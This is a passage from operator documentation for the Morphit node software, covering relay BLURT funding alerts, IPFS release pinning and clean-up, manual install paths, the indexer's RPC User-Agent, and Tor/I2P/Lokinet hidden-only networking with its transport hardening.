   (Substitute your own names. `WITH (FORCE)` closes any connection still
   open to the database, which would otherwise stop the drop; it needs
   PostgreSQL 13 or later. This is the same drop-and-recreate you'd do to
   switch chains — see §25. When fast-sync leaves a database it must not
   serve, it prints this command with your own names filled in.)

3. **Start the indexer again:**

   ```
   sudo systemctl start morphit-indexer
   ```

   On boot it creates the current schema from scratch, then begins syncing
   from the chain. A fresh indexer reports `degraded` until it catches up —
   that's normal.

   **Then start the relay**, once the indexer answers — when
   `sudo morphit-ops health` shows the indexer answering:

   ```
   sudo systemctl start morphit-relay
   ```

4. **(Optional) Skip the long re-sync.** A full re-sync from genesis can take
   a while. To jump the cursor close to the chain head instead:

   ```
   sudo morphit-ops fast-forward
   ```

   (You can pass a specific block number — `morphit-ops fast-forward BLOCK` —
   but with no argument it advances to a recent block for you.)

5. **Confirm:**

   ```
   sudo morphit-ops doctor
   ```

   You want `Database schema (matches this version)`.

## 47. Keeping the relay funded — low-BLURT notifications

The relay creates each account with a direct `account_create` op, paying
the chain `account_creation_fee` (≈100 BLURT) **inline** from its liquid
BLURT (Blurt disabled the Account-Creation-Token model at hard fork 2 —
ADR-0010, as amended 2026-06). So signup readiness gates on one thing: the
relay's **liquid BLURT balance**. When it can't cover the fee plus a small
margin, signups fail with `relay_out_of_funds` until you top it up;
recovery is automatic on the next health poll (~30s). There is nothing to
"mint" and no buffer to maintain — keep `@morphit-relay` funded (see §0a
for the math) and let it tell you, over Matrix, when to add more.

### 47.1 Get notified when BLURT runs low (so you can top up)

Two complementary signals, both delivered to your Matrix alert DM by the
matrix-bot (which reads the indexer/relay JSON journal). Set
`MORPHIT_MATRIX_BOT_ALERT_MXID=@you:your.server` for the bot and run it.

1. **On-chain balance threshold (indexer).** Opt-in; default off. In the
   indexer env:

   ```
   MORPHIT_INDEXER_OPERATOR_BALANCE_INTERVAL_MS=300000
   MORPHIT_INDEXER_OPERATOR_BALANCE_RELAY_THRESHOLD_BLURT=300
   ```

   The indexer watches `@morphit-relay`'s liquid balance and fires
   `operator-balance:low_balance` → Matrix when it drops below the
   threshold (CRITICAL at zero — the relay has halted; WARN above zero).
   Hysteresis means one alert per downward crossing, plus a
   `balance_recovered` when your top-up lands. **Set the threshold above
   roughly one week of signup fees** so the warning arrives with real lead
   time — well into the thousands of BLURT for a busy instance; 300 suits a
   quiet one. (See also §16.)

2. **Signups actually down (relay, CRITICAL).** Automatic, no config: the
   relay's health poller watches its own liquid balance; the moment it
   drops below the account-creation fee + margin — meaning signups are
   being REFUSED with `relay_out_of_funds` right now — it emits
   `relay-acts:relay_low_balance_for_signups` (CRITICAL → Matrix), naming
   the account, the balance, and the BLURT required.

To top up: transfer liquid BLURT to `@morphit-relay`. Signups recover on
their own within ~30 seconds — no command to run.

## 48. IPFS release hosting — every instance pins the signed release

Every Morphit instance runs a small **IPFS (Kubo) node** that pins THIS
instance's current signed release. The point is decentralization
(priority #2): if the code lived only on a handful of pinning services
(Pinata, Storacha, …) and they all dropped it, the IPFS copy would
vanish. With every operator pinning, the signed release is served from as
many IPFS nodes as there are instances — and operators keep 90% of
the BLURT listing fees, so hosting the release they run is the quid pro
quo. **This is ON by default.** (The code never disappears regardless —
it is also on eighteen git mirrors and anchored on-chain — but this keeps the
*IPFS* copy alive without depending on any single provider.)

### How it works

1. The instance's own indexer already reads `morphit_release_v1` from the
   chain, so `/v1/release` now carries the release's `distribution` block,
   including its `ipfs_cid` (a **directory CID** — the tarball, notes, and
   `metadata.json`). No third party is trusted for the CID.
2. `morphit-ipfs-pin.sh` (on a timer + at boot) reads `ipfs_cid` from
   `/v1/release` and runs `ipfs pin add` **by CID** — it fetches and keeps
   the exact bytes the chain anchors, so the node serves the same CID
   everyone else does. Only the release maintainer ever *publishes* the
   IPNS name; instances just *provide* the content it resolves to.
3. The node is deliberately light (priority #4): the Kubo **`lowpower`
   profile**, a small connection cap, loopback-only API/gateway, and
   periodic GC. The content it keeps is the release directory it runs (plus
   the previous one and the fast-sync snapshots — see "Clean-up" below).

### Setup

**Ansible installs get it automatically** — the `ipfs` role runs by
default (`enable_ipfs: true` in `group_vars/all.yml`). It installs Kubo
(pinned `morphit_kubo_version`, checksum-verified), initialises the repo,
and enables the daemon + the `morphit-ipfs-pin.timer`. To pin Kubo's exact
bytes, set `morphit_kubo_sha512`. To opt a host out, set `enable_ipfs:
false` for it in inventory.

**Hand-managed installs** (no Ansible): run the shipped setup once, or pick
it from `morphit-ops harden` → "Set up IPFS release hosting":

```sh
sudo sh ops/ipfs/morphit-ipfs-setup.sh
```

It installs Kubo + the pinning service/timer idempotently. Then:

```sh
systemctl status ipfs morphit-ipfs-pin.timer
sudo systemctl start morphit-ipfs-pin.service    # pin right now
journalctl -u morphit-ipfs-pin -e --no-pager
```

**Kubo itself is updated on upgrade (v1.24.9).** Neither path above runs again on an installed node, so `morphit-ops upgrade` brings an installed `/usr/local/bin/ipfs` that is older than the release's Kubo (now v0.43.1) up to it: from the offline bundle's `vendor/kubo` when the upgrade brought one, else downloaded from dist.ipfs.tech or Kubo's GitHub release (a zero-clearnet node: through Tor only), and kept only when its SHA-512 is the pinned one. A running `ipfs` is restarted and must answer on the new version; if it does not, the previous binary is put back and `ipfs` restarted on it. A newer Kubo you installed yourself is left alone. You will see "IPFS (Kubo): updated v0.42.0 → v0.43.1 …"; no message means it was already current.

**Where the pinner asks for the release.** It reads `MORPHIT_RELEASE_URL` from `/etc/morphit/ipfs-pin.env`, default `http://127.0.0.1:8081/v1/release`, your indexer's own port. If that does not answer, it tries the indexer on the Docker bridge addresses (`172.18.0.1:8081`, then `172.17.0.1:8081`; override the list with `MORPHIT_RELEASE_URL_FALLBACKS`). When a fallback works, it logs which one and the line to put in `ipfs-pin.env`. The IPNS rebroadcast does the same.

Until the final v1.18.0 review the default port was **8088**, where nothing listens. Every run then failed to reach the indexer, logged it, and exited 0, so the timer looked healthy while nothing was pinned. The setup script, the Ansible role and the desktop upgrade notice had the same wrong port, and all now use 8081. If `ipfs pin ls --type=recursive` on your box shows no release CID, run `sudo systemctl start morphit-ipfs-pin.service` once after upgrading. The journal line says which address answered.

### Clean-up (v1.20.0)

Nothing used to let go of old releases (each ~35 MB) or of the daily indexer snapshots (and the copy the
snapshot publisher stages inside the IPFS repo), so the IPFS repo only grew. `morphit-ipfs-gc` now runs
weekly (and once during every `morphit-ops upgrade`) and unpins what is superseded, then reclaims the space:

- releases: it keeps the one the chain anchors now, the previous one, anything newer (a release seeded
  before its broadcast), and the one the node is running. If the node's indexer does not say which
  release is current, it keeps them all.
- snapshots: it keeps the one the chain anchors (as the snapshot mirror last verified it), everything
  newer, and two older ones. If the mirror has not recorded one yet, it keeps them all.
- anything else pinned on the node is never touched. It needs no network (safe on a tor-only node).

See what it would do (on the node):

```sh
sudo sh /usr/local/lib/morphit/morphit-ipfs-gc.sh --dry-run
```

Its runs (on the node): `sudo journalctl -u morphit-ipfs-gc` and `systemctl list-timers morphit-ipfs-gc.timer`.

### Verifying + footprint

`ipfs pin ls --type=recursive` on the box lists the pinned release CID; it
should match `distribution.ipfs_cid` from `/v1/release` (and the on-chain
anchor). Resource use is modest — a low-power DHT participant plus a few MB
of pinned content — but it is a running daemon; a memory- or bandwidth-
constrained box can opt out as above. The pinning service is non-fatal by
design: a Kubo outage or a slow fetch never affects the site.

## 49. Advanced install paths — Ansible playbook or build-from-source

The friendly one-command install (`sudo bash morphit-setup.sh` → "Full guided install") is the recommended path for everyone and is documented in `RUN-A-MORPHIT-NODE.md`. This section is for operators who would rather drive the install by hand: run the Ansible playbook themselves, or build from source and install the prerequisites manually. Both reach the same hardened end state; neither is a "lighter" install.

### 49a. Run the Ansible playbook yourself

Morphit ships an **Ansible playbook** that does the whole operating-system setup on a fresh Ubuntu box — it installs Node.js and PostgreSQL, builds the app, lays down the background services, and deploys the website and the read-only helper. You fill in a couple of small config files and run one command:

```sh
cd ops/ansible
# 1. Tell it which machine(s) to set up.
cp inventory/hosts.yml.example inventory/hosts.yml
$EDITOR inventory/hosts.yml

# 2. Fill in the non-secret settings (your domain, your Blurt account, etc.).
$EDITOR group_vars/all.yml

# 3. Put your secrets in an encrypted vault.
cp group_vars/vault.yml.example group_vars/vault.yml
$EDITOR group_vars/vault.yml
ansible-vault encrypt group_vars/vault.yml

# 4. Run it.
ansible-playbook -i inventory/hosts.yml playbook.yml --ask-vault-pass
```

When it finishes, **everything is installed and running** — the app and background services, HTTPS with automatic renewal, the BunkerWeb firewall, your Tor `.onion` and I2P addresses, and full server hardening. There is nothing more to switch on; go straight to registering as an operator (`RUN-A-MORPHIT-NODE.md` §8). TLS is already obtained + auto-renewing (§35) and BunkerWeb is already on (§32).

### 49b. Configure only — you install the prerequisites (build from source)

If you would rather install the prerequisites yourself and just have `morphit-ops` write your configuration, this is the path. (It is the **"Configure only"** choice in the installer.)

Install **Node.js 22**, **PostgreSQL 14.x or higher**, and **nginx** from your system's package manager (`psql --version` should read 14.x or higher). Then get Morphit and build it from source:

```sh
cd ~
git clone https://git.agorise.net/agorise/morphit.git
cd morphit
npm install
npm run build --workspaces --if-present
```

`npm install` pulls in the libraries (a few hundred MB — normal) and creates the `morphit-ops` command you use for everything else. It also wires up Morphit's internal **workspace symlinks** (`@morphit/asset-registry` and friends). If you ever run the test suite before `npm install` finishes and see `ERR_MODULE_NOT_FOUND` complaining about `@morphit/asset-registry`, that just means the symlinks are not in place yet — run `npm install` and it clears up. **Re-run `npm install` after every `git pull`.**

Now run the installer and choose **"Configure only"** when it asks:

```sh
sudo npm exec --offline --workspace apps/ops-cli morphit-ops -- install   # from the repo root, after npm install
```

It checks your prerequisites (Node 22, PostgreSQL, git), runs the **setup wizard**, and offers to harden the server. On this path it deliberately does **not** install Node/PostgreSQL or the background services for you — that is what the guided install (or the playbook in §49a) is for — so set up the database and services next.

**Database.** Pick a strong password (`openssl rand -base64 32`), save it, then create the role and database:

```sh
MORPHIT_INDEXER_DB_PASSWORD='<your-strong-password>' \
    sudo -E -u postgres psql -f ops/postgres/init.sql
cd apps/indexer && npm run migrate && cd ../..
```

The init script refuses to run with a placeholder like `__SET_BEFORE_DEPLOY__` or `CHANGEME` — that is on purpose, so nobody ships with an example password. (Full sentinel details: §30.)

**Background services.** The shipped unit files assume the default `/opt/morphit` path, so instead of editing them by hand, run the **path-aware installer** — it detects where you actually cloned the repo and writes the services with the correct paths:

```sh
sudo bash ops/scripts/install-systemd-units.sh
# The units run as root and source these env files; keep them
# root-owned, group-readable by the morphit service group (0640):
sudo chown root:morphit /etc/morphit/indexer.env /etc/morphit/relay.env
sudo chmod 0640 /etc/morphit/indexer.env /etc/morphit/relay.env
sudo systemctl enable --now morphit-indexer morphit-relay
```

**nginx.** Serve the built website over HTTPS and proxy the API to the local services. The shipped `ops/nginx/web.conf` is a complete, ready-to-adapt server block — copy it and change `yourdomain.com` to your domain. Keep its security headers and no-cache rules byte-for-byte (§15 for the headers; "Caching the update surface" / §14 for the no-cache blocks and the header-inheritance caveat). One thing worth setting while you are in there: the live-chat endpoints (`/v1/chat/…/stream` and `/v1/chat-activity`) are held-open "streaming" connections, so instead of the usual per-minute request limit they want a **per-visitor cap on how many streams one address can hold open at once** (a generous number — a few dozen). The exact `limit_conn` snippet is in the BunkerWeb / reverse-proxy section (§32).

Then turn on HTTPS with a free Let's Encrypt certificate — `sudo morphit-ops ssl setup` prints the exact `certbot` line for your domain (§35) — and register as an operator (`RUN-A-MORPHIT-NODE.md` §8).

## 50. How your indexer treats the public Blurt RPC nodes (User-Agent + rate limits)

The public Blurt RPC nodes are run by volunteers, for free, and Morphit leans on them. Your indexer is built not to abuse that: it caps its own request rate, backs off exponentially when a node pushes back, jitters its retries so every Morphit instance in the federation does not stampede the same node at the same second, and fetches blocks in batches of 20 rather than one request at a time when it is catching up after downtime. If a node's firewall refuses those batches (some public nodes return an HTTP 406/403 to a batched request while serving single ones fine), your indexer notices and quietly switches to one-at-a-time for that node — so a single strict node cannot stall your catch-up, and you never have to hand-pick endpoints (since v1.8.1). (Endpoint selection itself: §22.)

It also **says who it is**. Every request your indexer makes to a Blurt RPC node carries:

```
User-Agent: Morphit/<your indexer version> (+https://git.agorise.net/agorise/morphit)
```

(`<your indexer version>` is the same version `/v1/health` reports — so an operator can tell an old instance from a current one.) Node's built-in `fetch` sends `user-agent: node` by default — the same string as every anonymous script on the internet, exactly what bot-detection rules are written to catch — and it gives an RPC operator nobody to contact if your traffic misbehaves. Naming ourselves means an operator who wants us to back off can find us instead of just blocking us. Two of Morphit's own background jobs identify themselves more precisely still — `morphit-indexer/federation-probe` and `morphit-indexer/signup-anomaly-probe` — because a node operator reading logs is better served by "which job" than by "which app".

**Be aware of what this means for your server.** The header goes on *every* outbound request your indexer makes — the Blurt RPC nodes, the BLURT price feed, and the federation probe that checks other instances. So any host your indexer contacts learns that the IP calling it is running Morphit, and which version. Your server's IP is visible to those hosts either way, and the public instances list already names the instances that want naming; but if you are running an instance you would rather nobody enumerate, know that this header is one of the ways they could. It says nothing whatsoever about your *users* — their browsers are not touched by this; their requests go to your indexer, not through it. You do not configure any of this and there is nothing to tune.

## 51. Optional: censorship-resistant chain reads over hidden-service RPC

By default your indexer reads the Blurt chain from the canonical clearnet RPC pool over HTTPS. If you'd rather your node reach the chain over **Tor and/or I2P** — so that no clearnet RPC operator, and no network observer, sees which chain data your instance fetches — you can add hidden-service RPC endpoints (`.onion` / `.b32.i2p`) to the pool. The 14 public hidden nodes are in the pool by default (`MORPHIT_INDEXER_HIDDEN_RPC_ENDPOINTS` defaults to them; set it to empty to drop them); they are used only where a Tor daemon and/or `i2pd` answers on the indexer host.

### What it does

The indexer probes and reads from hidden endpoints server-side (the browser never touches them). A `.onion` endpoint is routed through your local **Tor SOCKS proxy** (default `127.0.0.1:9050`); a `.b32.i2p` endpoint through your local **i2pd HTTP proxy** (default `127.0.0.1:4444`). Clearnet endpoints are completely unaffected — they keep going out directly, exactly as before. Hidden endpoints join the same pool: the quorum chain-consistency cross-check runs across them, and they appear on the stats page's RPC endpoints card with a **Tor** / **I2P** badge. If a hidden node (or the local proxy) is unreachable, the pool simply uses a clearnet node — reads never block on the hidden tier.

### Enabling it

1. Install and run Tor and/or `i2pd` on the indexer host (a hidden-service RPC node package such as [`hidden-rpc`](https://git.agorise.net/agorise/hidden-rpc) publishes suitable nodes and their addresses).
2. Set the endpoints (comma-separated, `http://` — these transports are self-authenticating and need no TLS):

```
MORPHIT_INDEXER_HIDDEN_RPC_ENDPOINTS=http://<onion-or-b32.i2p-host>:8091,http://<...>:8091
```

3. Optionally override the proxy locations if yours differ from the defaults:

```
MORPHIT_INDEXER_TOR_SOCKS=127.0.0.1:9050
MORPHIT_INDEXER_I2P_HTTP_PROXY=127.0.0.1:4444
```

Only genuine `.onion` / `.b32.i2p` hosts are accepted in `MORPHIT_INDEXER_HIDDEN_RPC_ENDPOINTS` — a clearnet URL is rejected, so this knob can never be used to point the pool at a private internal address. Setting it to empty drops the hidden nodes from the pool.

### Hidden-only: no clearnet RPC at all

Empty `MORPHIT_INDEXER_RPC_ENDPOINTS` entirely, keeping only hidden endpoints, and the indexer becomes **hidden-only**: it refuses every public clearnet host, fail-closed, rather than reach one. Since v1.18.0 that refusal covers every outbound path in the indexer, including the ones that bring their own transport instead of going through the shared router. The two that matter:

- **The federation directory.** A hidden-only indexer does not contact a clearnet peer's origin — not to probe it, not even to look up its name. It probes each peer over the hidden addresses that peer published on chain (Tor, I2P, Lokinet). A peer that published none is **listed** on the strength of its signed registration (`last_probe_error = clearnet_peer_not_probed_hidden_only`), never marked unreachable. That is a request this node chose not to make, not evidence about the peer. Before this release the probe looked names up with the system resolver and connected to clearnet peers directly from your server's address, on every scan.
- **Prices.** A hidden-only node prices from the federation: the median of peers' own prices, sampled over their hidden addresses (I2P first, then Tor, then Lokinet). The sampler therefore always runs on a hidden-only node, whatever `MORPHIT_INDEXER_PEER_PRICE_MONITOR_ENABLED` says. Before this release it was off by default, and when switched on it could not fetch a hidden address at all. Either way the federated median never had a sample, and prices fell back to your own trades or the static floor.

**The relay has its own list, and has to be hidden-only too.** The relay broadcasts signups and relayed transfers from its own chain endpoint list, `MORPHIT_RELAY_BLURT_RPC`, and emptying the indexer's list does not change it. Since v1.18.0 the relay runs the same router as the indexer. Give it hidden endpoints (`MORPHIT_RELAY_HIDDEN_RPC_ENDPOINTS`, which defaults to the public hidden nodes) and empty `MORPHIT_RELAY_BLURT_RPC`, and it refuses every public clearnet host, fail-closed. A tor-only Ansible install now sets this for you.

**Existing nodes are fixed on upgrade.** `morphit-ops upgrade` checks the relay whenever the indexer uses no clearnet. If the relay's clearnet list is set nowhere, it appends a marked block to `/etc/morphit/relay.env` (or `/opt/morphit/morphit.env` when there is no `relay.env`):
- `MORPHIT_RELAY_BLURT_RPC` emptied;
- the indexer's hidden endpoints and proxies, where the indexer sets them.

That empty-list state is what every earlier tor-only install had. A list you set yourself is never rewritten: the upgrade warns and names the line instead. It reads the files as the services do (sourced by bash, in the units' order, last assignment wins), so an override in `relay.env` counts over `morphit.env`. To undo it, delete the block.

**The upgrade checks that it worked, and says what it saw.** Before appending, it copies the file to `<file>.before-v1.18.0-relay-heal`. It then restarts the relay and reads the relay's own `/v1/health`, with a spinner while it waits (up to a minute). This heal runs first among the upgrade's self-heals, and a failure in one heal does not stop the others. One of five things is printed:

| What you see | What happened |
| --- | --- |
| "The relay now reaches the chain over hidden services only — checked: it restarted, and its own health report says so." | Done and verified. |
| "The relay is not running now; it will use hidden services only when it next starts." | The setting is in place; there was nothing running to check. |
| "The relay restarted and is working, but it still reports that it uses clearnet RPC…" | Another env file sets `MORPHIT_RELAY_BLURT_RPC` after ours. The message names the file ours went into. Find the other assignment and empty it. |
| "The relay restarted with hidden-only RPC and is still starting: its first chain read over Tor/I2P can take a few minutes. The setting … is kept." | Normal on a slow Tor/I2P link. The relay only starts answering after its first chain read, which tries each hidden endpoint in turn with a 60-second timeout. Nothing to do; `journalctl -u morphit-relay -f` shows it finish. |
| "The relay kept failing after being set to hidden-only RPC, so … was put back as it was…" | systemd reported the relay failed or restarting it (a crash loop). The file was restored from the copy and the relay restarted on its previous settings. `journalctl -u morphit-relay` shows why it did not start, and the next upgrade tries again. |

Until the v1.18.0 deep audit fixes, a relay that had not answered within a minute was put back on its previous (clearnet) settings even when it was only slow. On a tor-only node whose first hidden endpoint is slow, that happened on every upgrade. Now only a relay that systemd reports as failing is put back.

Before the final v1.18.0 review the first message was printed as soon as the lines were written, before any restart and without checking anything.

**If an upgrade rolls itself back after this heal ran** (for example a service fails to restart), a v1.18.0 or later `morphit-ops` puts `/etc/morphit/relay.env` back from the copy, along with any systemd unit it refreshed, before restarting services. The upgrade *to* v1.18.0 is still run by your older `morphit-ops`, whose rollback does not know about the copy (see "Upgrading: what the first upgrade to a new release still runs on old code" below). **If you roll back to a release before v1.18.0 by hand, or that older rollback ran,** put the relay's file back too. An older relay has no hidden endpoint list, so with an empty `MORPHIT_RELAY_BLURT_RPC` it may not start. On the node:

```
sudo cp /etc/morphit/relay.env.before-v1.18.0-relay-heal /etc/morphit/relay.env
sudo systemctl restart morphit-relay
```

(Use `/opt/morphit/morphit.env.before-v1.18.0-relay-heal` instead if the heal wrote to `morphit.env`; the upgrade names the file it used.)

A hidden-only relay sends no Web Push: a browser's push service is a public clearnet host, so delivering to it would contact the open internet. In-app notifications are unaffected.

What happens to users who subscribed before:
- **Subscriptions are kept,** so push resumes if the relay stops being hidden-only.
- **Their queued pushes don't pile up.** The indexer keeps queueing them, and a janitor retires and prunes the queue by the sender's own rules (`pushMaxAgeSeconds`, then the tombstone retention: an hour, and 24 hours for chat and order rows since v1.21.14), logged as `push_queue_janitor`.
- **Their browsers are told the truth.** The push endpoints answer `503 {"status":"push_disabled","reason":"hidden_only"}`, and the settings page shows why push is off here instead of "subscribed".

The relay reports `hidden_only` on its `/v1/health`, and the indexer's `clearnet_eliminated` requires it (`relayHidden` in `clearnet_eliminated_missing`). Before this release the relay had no router and no hidden endpoints, and on a tor-only node it reached the chain over clearnet from your server's address. The instance claimed zero clearnet regardless, because the claim was computed from the indexer alone.

### How fast chat reaches other instances

Before a chat message is in a block, your indexer pushes it to the other
instances in the federation directory so it shows there within seconds. The
rules (source: the header of `apps/indexer/src/indexer/chatFastFederation.ts`):

- **Only verified peers.** A push goes only to an instance a probe has
  verified (`good` after a real probe, `quiet` or `syncing`) — never to a bare
  on-chain registration, which anyone can create, and never to one that is
  unreachable, stale, mismatched or `clearnet_blocked`.
- **Only over Tor, one fresh circuit per push.** Every push uses a new Tor
  circuit (random SOCKS credentials, so Tor's `IsolateSOCKSAuth` keeps it
  apart): to the peer's `.onion`, or to its https origin through a Tor exit.
  There is no direct clearnet connection, no pooled or kept-warm connection,
  and no I2P or Lokinet route (their proxies cannot isolate one request from
  the next). One push carries one sender's messages only.
- **No Tor, no fan-out.** A node with no Tor configured (blank
  `MORPHIT_INDEXER_TOR_SOCKS`) does not push at all, and one whose Tor is
  down still tries but delivers nothing. Its users' messages reach other instances through each
  receiving instance's head tailer: once the message is in a block (up to
  3 s), at that instance's next poll (1 s by default), plus one block read.
  Two people on the node itself are not affected: local delivery needs no
  Tor. Every guided install sets up Tor, so this is a node whose Tor was
  turned off or has stopped.
- **No push to I2P-only or Lokinet-only peers**, nor to a clearnet-only peer
  from a hidden-only node: there is no Tor address to push to, and those
  peers' users get the head-tailer route above.
- **Two addresses, hedged (v1.21.14).** The peer's onion is tried first. If
  it has not answered within 2 s — a fresh onion rendezvous can be slow —
  the peer's `https://` origin, through a Tor exit, is tried beside it; at
  once if the onion attempt failed without an answer. Each attempt has 4 s.
  The first to deliver wins and the other is cancelled. A peer that answered
  with an HTTP error is not tried again elsewhere.
- **Several senders at once (v1.21.14).** One push per sender per peer is in
  flight at a time, up to 8 per peer, each on its own circuit, so people
  writing to users of the same instance at the same moment no longer queue
  behind each other.
- **Which peers, and how often.** At most 40 peers, ranked by probe status
  and then by origin; the list is re-read every 5 minutes, so a newly
  verified peer can wait that long for its first push.
- **What a verified peer still learns:** the signed message (sender,
  recipient, order tag, ciphertext — all public on chain seconds later) a few
  seconds early, and when it arrived. Nothing in the push or the circuit it
  arrives on names the instance that sent it. A message your instance could
  verify itself is pushed before the Blurt node has accepted it, so a peer
  can receive a message that never reaches the chain.

### Blanking a proxy setting is a real switch, not a no-op

`MORPHIT_INDEXER_TOR_SOCKS` and `MORPHIT_INDEXER_I2P_HTTP_PROXY` default to `127.0.0.1:9050` and `127.0.0.1:4444`, and those defaults apply **whether or not the daemon behind them exists**. Setting one to an empty string is how you tell the indexer you do not run that daemon, and it is worth doing: a blank setting takes that network's addresses out of the peer lists (probes, price sampling) up front instead of after a refused connection. Blanking the Tor setting also turns fast-chat fan-out off (above).

Leaving it at the default when the daemon is absent is not broken. Since v1.18.0 the indexer asks each local daemon directly, at boot and every minute: a TCP connection to the Tor and I2P proxies, and — only where Lokinet is switched on, see below — `localhost.loki`, the one `.loki` name lokinet answers with your own address. A network whose local end does not answer is taken off the peer lists before the first request. The answers are in `/v1/health` as `localTransports` (`null` for a daemon you blanked, or for Lokinet when it is off). On Lokinet the check also settles an old ambiguity. Your router down and a peer's dead `.loki` name used to look identical. With your router answering its own name, a peer whose name is dead is now recorded as the peer failing, and stops holding a fan-out slot.

### Lokinet is opt-in: `MORPHIT_INDEXER_LOKINET`

Tor and I2P are reached through a proxy, so a `.onion` or `.b32.i2p` name only ever goes to your own Tor or i2pd. Lokinet has no proxy: a `.loki` name is looked up through the system's resolver, and on a box that does not run lokinet that resolver is your ISP's. Before the final v1.18.0 review every indexer did that — the liveness check above asked for `localhost.loki` once a minute, and every peer that published a `.loki` address was looked up on each warm-up and send — so a tor-only home server told its ISP's resolver it was a Morphit node, sixty times an hour. No install path sets lokinet up, so that was every node.

The indexer now leaves `.loki` alone unless you say you run lokinet:

| `MORPHIT_INDEXER_LOKINET` | Meaning |
| --- | --- |
| *(unset)* or `auto` | On only if this instance publishes a Lokinet address (`MORPHIT_INSTANCE_LOKINET_ADDRESS` is set). An instance that publishes one must be running lokinet to be reached on it. |
| `on` (`1`, `true`, `yes`) | You run lokinet and want to reach other instances' `.loki` addresses, whether or not you publish one yourself. |
| `off` (`0`, `false`, `no`) | Never look up a `.loki` name, even if you publish one. |

When it is off, `.loki` addresses are dropped from the federation probe, a `.loki` request is refused before any lookup, and `localTransports.loki` reads `null`. Lokinet never appears in `networksDown` on a node that does not run it. Nothing else changes: a peer that also publishes an onion, an I2P address or a clearnet origin is reached there.

### Transport hardening in the final v1.18.0 review

These change what your node does on the network without any setting to change.

**A name is never "local" because of how it is spelled.** The router used to treat any host whose name _started_ like a private address — `10.`, `127.`, `192.168.`, `172.16`–`172.31.`, `169.254.` — as local, and let it through even on a hidden-only node. So `https://10.anything.example` was looked up with your ISP's resolver and connected to from your own address. Anyone could register such an origin on chain, and every chat message then went to it. Now only an **address** (an IP literal in a private, loopback or link-local range, or `localhost`) is local; every **name** is public, and a hidden-only node refuses it. Registration also rejects an origin whose leading labels spell a private address (`origin_ip_like_name`) and any non-public address literal, including IPv4-mapped IPv6 and CGNAT (`origin_private`). A two-label name such as `10.tv` is still accepted. On a hidden-only node the federated-chat peer list no longer offers a peer's clearnet origin at all.

**Chain RPC nodes cannot redirect you.** The indexer's and relay's Blurt RPC calls, the batch block reads and the RPC health probe no longer follow redirects, and they stop reading a reply past 32 MiB (1 MiB for the health probe). A node that answers with a redirect is treated as failing and the pool moves to another one. Before, a node listed in the on-chain directory could send your indexer or relay to an address on your own machine.

**The router is always installed.** It used to be installed only when hidden RPC endpoints were configured. But the on-chain RPC directory adds `.onion` and `.i2p` nodes to every node's pool, and without the router those names were looked up with your ISP's resolver. A node with clearnet RPC endpoints runs it in `allow` mode, where clearnet works exactly as before. A node whose clearnet list `MORPHIT_INDEXER_RPC_ENDPOINTS` is empty now counts as hidden-only even when it reads only from a co-located blurtd and has no hidden endpoints: it contacts no clearnet host (loopback is still allowed), and says so at boot with `local_chain_only`. The rest of the indexer already treated an empty clearnet list as hidden-only (federated price, peer sampling); the probe, chat and FX sources now agree with it. The relay re-reads the on-chain RPC directory every 10 minutes (before v1.20.0, only at boot).

**The "no clearnet Matrix" leg reads the alert bot's real settings.** `clearnet_eliminated` used to check `MORPHIT_INSTANCE_MATRIX_HOMESERVER`, which nothing sets, so it always passed. It now reads `/etc/morphit/matrix-bot.env`, the file the bot's unit loads. The leg (`matrixClean` in `clearnet_eliminated_missing`) passes only when:

- the file is absent, or has no `MORPHIT_MATRIX_BOT_ALERT_MXID` (the bot exits at start); or
- the bot's `MORPHIT_MATRIX_BOT_HOMESERVER` is on this machine (loopback); or
- the homeserver is a `.onion` address and the bot reaches it through a Tor proxy on this machine (`MORPHIT_MATRIX_BOT_SOCKS_PROXY=socks5h://127.0.0.1:9050`, or the same with `socks5://`). A tor-only install, and `sudo morphit-ops matrix setup` on a tor-only node, write that proxy line for you.

The default homeserver, `https://matrix.org`, is clearnet, so a tor-only node with Matrix alerts switched on no longer claims zero clearnet. A `.onion` homeserver without that proxy, or an `.i2p` homeserver (the bot has no way to reach I2P), fails the leg: the bot would hand the name to the system's resolver. The indexer runs as its own user (`morphit-indexer`) and cannot read the bot's env file, which holds the bot's access token, so it reads a secret-free summary instead: `/etc/morphit/matrix-bot.posture`, written by the `matrix_bot` role. If it cannot read either, the leg fails, because unknown is not clean. To keep the claim on a tor-only node, clear the alert address, on your server: `sudo morphit-ops matrix clear`.

### If you run the Java I2P router instead of i2pd

The indexer reaches a `.b32.i2p` peer by issuing an HTTP `CONNECT` to your I2P HTTP proxy. Both i2pd and the Java router accept this, on any port — but the **Java router has a setting that disables it**: with `i2ptunnel.httpclient.allowInternalSSL=false` (and `sslManuallySet` present) on the HTTP client tunnel, `CONNECT` to in-network destinations is refused outright, port 80 included. The default is to allow it. i2pd has no equivalent setting and cannot be configured to refuse.

If you run the Java router and have turned that off, your indexer cannot reach I2P peers (probes, price sampling — fast chat itself never uses I2P) — and, since v1.18.0, your indexer can say so. The refusal is not a connection failure: your proxy is running, accepts the connection, and answers the `CONNECT` with an HTTP status. Until this release that was recorded as the *peer* refusing your message, so the symptom was a rising failure count against instances that were perfectly healthy, with nothing anywhere naming your own router.

Your indexer now recognises a refused `CONNECT` as possibly its own fault and reports it. **Which field it appears in depends on how many I2P peers you have**, and this is worth knowing before you go looking:

- A router refusing by policy refuses **every** destination, so two different I2P peers fail on the first batch and I2P is named in `networksDown`. Two addresses belonging to the same peer count once.
- With exactly **one** I2P peer in your directory it cannot be corroborated, so it shows as `networksSuspected: {"i2p": 1}` instead and `networksDown` stays empty. That is the rule declining to convict on one address, not a missing field.

Why the caution: a status alone cannot tell "I refuse all tunnels" (yours) from "I cannot reach that destination" (theirs), and which status means which differs between routers. Rather than guess, the indexer waits for a second address to agree. If you want to check the setting directly rather than read it off the health block, that is faster: look for `i2ptunnel.httpclient.allowInternalSSL` on the HTTP client tunnel.

